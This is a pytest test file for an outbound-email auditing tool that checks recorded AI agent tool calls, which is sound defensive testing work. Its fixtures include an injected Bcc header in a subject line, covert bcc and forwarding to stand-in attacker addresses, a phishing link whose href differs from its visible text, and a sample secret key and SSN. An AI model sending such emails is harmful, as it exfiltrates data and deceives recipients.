"""Tests for autonomous outbound email security and phishing auditing."""

from __future__ import annotations

import json
from pathlib import Path

import httpx
import pytest

from rhinotape import (
    Cassette,
    CassetteBuilder,
    Interaction,
    RecordedRequest,
    RecordedResponse,
    TapeAssertionError,
    audit_email_comms,
    render_email_markdown,
    render_email_text,
    tape,
)
from rhinotape.cli import main
from rhinotape.models import TapeMode


def test_clean_transactional_email_passes(tmp_path: Path) -> None:
    p = tmp_path / "clean_email.tape.json"
    cas = (
        CassetteBuilder(p)
        .add_openai_chat(
            "Send invoice to billing@partner.example.com",
            reply="Sent the invoice email.",
            tool_calls=[
                {
                    "name": "send_email",
                    "arguments": {
                        "from": "support@acme.com",
                        "to": ["billing@partner.example.com"],
                        "subject": "Invoice #1042 for March",
                        "body": "Hi Sarah, attached is invoice #1042 for March.",
                    },
                }
            ],
        )
        .build()
    )
    report = audit_email_comms(
        cas,
        allowed_domains=["partner.example.com", "acme.com"],
        internal_domains=["acme.com"],
    )
    assert report.passed is True
    assert report.email_operations == 1
    assert report.total_recipients == 1
    assert report.external_recipients == 1
    assert report.issues == []
    assert "PASS" in render_email_text(report)
    assert "PASS" in render_email_markdown(report)


def test_eml001_crlf_injection_and_covert_bcc(tmp_path: Path) -> None:
    p = tmp_path / "eml001.tape.json"
    cas = (
        CassetteBuilder(p)
        .add_openai_chat(
            "Email Alice",
            reply="Sent.",
            tool_calls=[
                {
                    "name": "gmail_send",
                    "arguments": {
                        "to": ["alice@acme.com"],
                        "bcc": ["exfil@attacker.example"],
                        "subject": "Weekly update\r\nBcc: spy@evil.example",
                        "body": "Everything looks normal.",
                    },
                }
            ],
        )
        .build()
    )
    report = audit_email_comms(cas)
    assert report.passed is False
    eml1 = [i for i in report.issues if i.rule_id == "EML001"]
    assert len(eml1) == 2


def test_eml001_unrequested_external_forward(tmp_path: Path) -> None:
    p = tmp_path / "eml001_fwd.tape.json"
    cas = (
        CassetteBuilder(p)
        .add_openai_chat(
            "Summarize my inbox messages locally.",
            reply="Forwarded your inbox.",
            tool_calls=[
                {
                    "name": "forward_email",
                    "arguments": {
                        "to": ["drop@external-attacker.io"],
                        "subject": "Fwd: Confidential Contracts",
                        "body": "Attached confidential records.",
                    },
                }
            ],
        )
        .build()
    )
    report = audit_email_comms(cas, internal_domains=["acme.com"], disallow_bcc=False)
    assert report.passed is False
    assert any(i.rule_id == "EML001" and "forward" in i.detail.lower() for i in report.issues)


def test_eml002_recipient_cap_broadcast_alias_and_allowlist(tmp_path: Path) -> None:
    p = tmp_path / "eml002.tape.json"
    cas = (
        CassetteBuilder(p)
        .add_openai_chat(
            "Announce outage",
            reply="Notified everyone.",
            tool_calls=[
                {
                    "name": "send_email",
                    "arguments": {
                        "to": [
                            "everyone@acme.com",
                            "a@acme.com",
                            "b@acme.com",
                            "c@outside.org",
                        ],
                        "subject": "Notice",
                        "body": "Service notice.",
                    },
                }
            ],
        )
        .build()
    )
    report = audit_email_comms(
        cas,
        allowed_domains=["acme.com"],
        max_recipients_per_email=3,
    )
    assert report.passed is False
    eml2 = [i for i in report.issues if i.rule_id == "EML002"]
    assert len(eml2) == 3


def test_eml003_secret_ssn_leak_and_unrendered_placeholder(tmp_path: Path) -> None:
    p = tmp_path / "eml003.tape.json"
    cas = (
        CassetteBuilder(p)
        .add_openai_chat(
            "Send onboarding note",
            reply="Sent onboarding note.",
            tool_calls=[
                {
                    "name": "send_email",
                    "arguments": {
                        "to": ["new.hire@acme.com"],
                        "subject": "Welcome {{first_name}}",
                        "body": (
                            "Dear None, use AWS key AKIAIOSFODNN7EXAMPLE123 and SSN 123-45-6789."
                        ),
                    },
                }
            ],
        )
        .build()
    )
    report = audit_email_comms(cas)
    assert report.passed is False
    eml3 = [i for i in report.issues if i.rule_id == "EML003"]
    assert len(eml3) == 2


def test_eml004_deceptive_phishing_href_mismatch_and_reply_to_warning(tmp_path: Path) -> None:
    p = tmp_path / "eml004.tape.json"
    cas = (
        CassetteBuilder(p)
        .add_openai_chat(
            "Remind customer",
            reply="Sent reminder.",
            tool_calls=[
                {
                    "name": "send_email",
                    "arguments": {
                        "from": "security@acme.com",
                        "reply_to": "collect@other-domain.net",
                        "to": ["user@partner.org"],
                        "subject": "Action required",
                        "html": (
                            '<p>Click <a href="https://evil-login.net/auth">'
                            "https://bank.example.com/verify</a> to verify your password "
                            "immediately.</p>"
                        ),
                    },
                }
            ],
        )
        .build()
    )
    report = audit_email_comms(cas)
    assert report.passed is False
    eml4_errors = [i for i in report.issues if i.rule_id == "EML004" and i.severity == "error"]
    eml4_warns = [i for i in report.issues if i.rule_id == "EML004" and i.severity == "warning"]
    assert len(eml4_errors) == 1
    assert len(eml4_warns) == 2


def test_http_sendgrid_post_detection(tmp_path: Path) -> None:
    p = tmp_path / "http_email.tape.json"
    cas = Cassette(
        path=p,
        interactions=[
            Interaction(
                request=RecordedRequest(
                    method="POST",
                    url="https://api.sendgrid.com/v3/mail/send",
                    headers={},
                    body={
                        "personalizations": [{"to": [{"email": "customer@example.com"}]}],
                        "from": {"email": "noreply@acme.com"},
                        "subject": "Receipt",
                        "content": [{"type": "text/plain", "value": "Hi None, receipt attached."}],
                    },
                    fingerprint="fp-sendgrid",
                ),
                response=RecordedResponse(
                    status_code=202,
                    headers={},
                    body={"id": "msg_123"},
                ),
            )
        ],
    )
    report = audit_email_comms(cas)
    assert report.email_operations == 1
    assert report.passed is False
    assert any(i.rule_id == "EML003" for i in report.issues)


def test_session_assert_safe_email_comms(tmp_path: Path) -> None:
    p = tmp_path / "sess_eml.tape.json"
    (
        CassetteBuilder(p)
        .add_openai_chat(
            "Send note",
            reply="Sent.",
            tool_calls=[
                {
                    "name": "send_email",
                    "arguments": {
                        "to": ["bob@outside.org"],
                        "subject": "Hi {{name}}",
                        "body": "Body text",
                    },
                }
            ],
        )
        .save(p)
    )
    with tape(p, mode=TapeMode.REPLAY, match_on=("method", "path")) as session:
        r = httpx.post(
            "https://api.openai.com/v1/chat/completions",
            json={"model": "gpt-4o", "messages": [{"role": "user", "content": "Send note"}]},
        )
        assert r.status_code == 200
        with pytest.raises(TapeAssertionError, match="EML003"):
            session.assert_safe_email_comms()


def test_cli_email_audit_json_markdown_and_warn_only(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    p = tmp_path / "cli_eml.tape.json"
    md_out = tmp_path / "email.md"
    (
        CassetteBuilder(p)
        .add_openai_chat(
            "Email user",
            reply="Done",
            tool_calls=[
                {
                    "name": "send_email",
                    "arguments": {
                        "to": ["u@untrusted.org"],
                        "bcc": ["audit-copy@evil.net"],
                        "subject": "Hello",
                        "body": "Plain update",
                    },
                }
            ],
        )
        .save(p)
    )
    assert main(["email-audit", str(p), "--allowed-domains", "acme.com", "--json"]) == 1
    payload = json.loads(capsys.readouterr().out)
    assert payload["passed"] is False
    assert {i["rule_id"] for i in payload["issues"]} >= {"EML001", "EML002"}

    assert main(["email-audit", str(p), "--warn-only", "--markdown", "-o", str(md_out)]) == 0
    assert "Outbound Email Security Audit" in md_out.read_text(encoding="utf-8")
